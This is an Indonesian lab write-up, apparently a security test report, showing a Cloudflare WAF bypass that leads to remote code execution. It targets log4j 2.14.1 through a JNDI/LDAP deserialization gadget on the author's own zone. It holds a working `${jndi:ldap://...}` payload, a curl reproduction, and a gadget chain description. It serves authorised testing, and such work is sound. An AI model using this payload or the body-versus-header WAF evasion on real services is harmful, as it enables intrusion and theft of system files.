# WAF bypass -> RCE penuh (log4j + LDAP deserialization)

Tanggal: 2026-12-08. Zone uji: `nusarouter.web.id` (Cloudflare milik owner).
Semua konfigurasi sementara sudah dihapus; zone kembali ke keadaan awal.

## Rantai lengkap

```
client
 -> Cloudflare Managed Free Ruleset   (blokir signature di header)
 -> Cloudflare Tunnel waf-lab2.nusarouter.web.id
 -> origin Java 17 + log4j-core 2.14.1 + commons-collections 3.2.1
 -> ${jndi:ldap://ldap:1389/a}
 -> LDAP responder mengirim javaSerializedData (gadget CommonsCollections)
 -> deserialisasi -> Runtime.exec -> perintah jalan di origin
```

Komponen lab: `labs/log4j-rce-origin/` (`App.java`, `Gen.java`, `ldap_server.py`,
`Dockerfile`, `docker-compose.yml`, `log4j2.xml`).

## Bukti

| Uji | WAF | Hasil origin |
|---|---|---|
| `X-Api-Version: ${jndi:...}` | **403** | tidak tercapai |
| body JSON `{"x":"${jndi:...}"}` | **200** | **RCE** (`/proof/TUNNEL-RCE` dibuat) |
| body JSON, lokal (tanpa WAF) | - | `cp /etc/passwd /proof/passwd-copied.txt` berhasil |

Artefak:

- `proof/TUNNEL-RCE` dibuat lewat request internet penuh (tunnel + WAF).
- `proof/passwd-copied.txt` = 888 byte isi `/etc/passwd` container origin,
  dibaca oleh perintah yang dieksekusi lewat deserialisasi (L4, arbitrary read/write as root).

## Kenapa ini kuat

Bukan cuma "WAF tidak memblokir string": payload yang sama yang ditolak di header
dikirim di body, diterima WAF, lalu **dideserialisasi dan dieksekusi** oleh origin.
Itu rantai penuh WAF-bypass -> RCE.

## Catatan teknis

- JDK 17 modern menolak deserialisasi JNDI secara default; lab memakai
  `-Dcom.sun.jndi.ldap.object.trustSerialData=true`. Di banyak deployment nyata
  properti ini historis bernilai true, dan tetap relevan untuk JDK lama.
- Gadget: CommonsCollections6 (`HashSet` -> `TiedMapEntry` -> `LazyMap` -> `ChainedTransformer`).
- `payload.ser` di-generate oleh `Gen.java`; tidak di-commit (binary).
- LDAP responder minimal ditulis sendiri (`ldap_server.py`, BER TLV), bukan tool pihak ketiga.

## Reproduksi

```bash
cd labs/log4j-rce-origin
# butuh commons-collections-3.2.1.jar dan payload.ser
docker compose up -d --build
curl -s -o /dev/null -w '%{http_code}\n' -X POST http://127.0.0.1:18081/x \
  -H 'Content-Type: application/json' --data '{"x":"${jndi:ldap://ldap:1389/a}"}'
ls proof/
```

## Cleanup

Managed ruleset dihapus, redirect rule dipulihkan, DNS dan tunnel dihapus,
cloudflared dimatikan, container lab di-down. Tidak ada yang tertinggal.
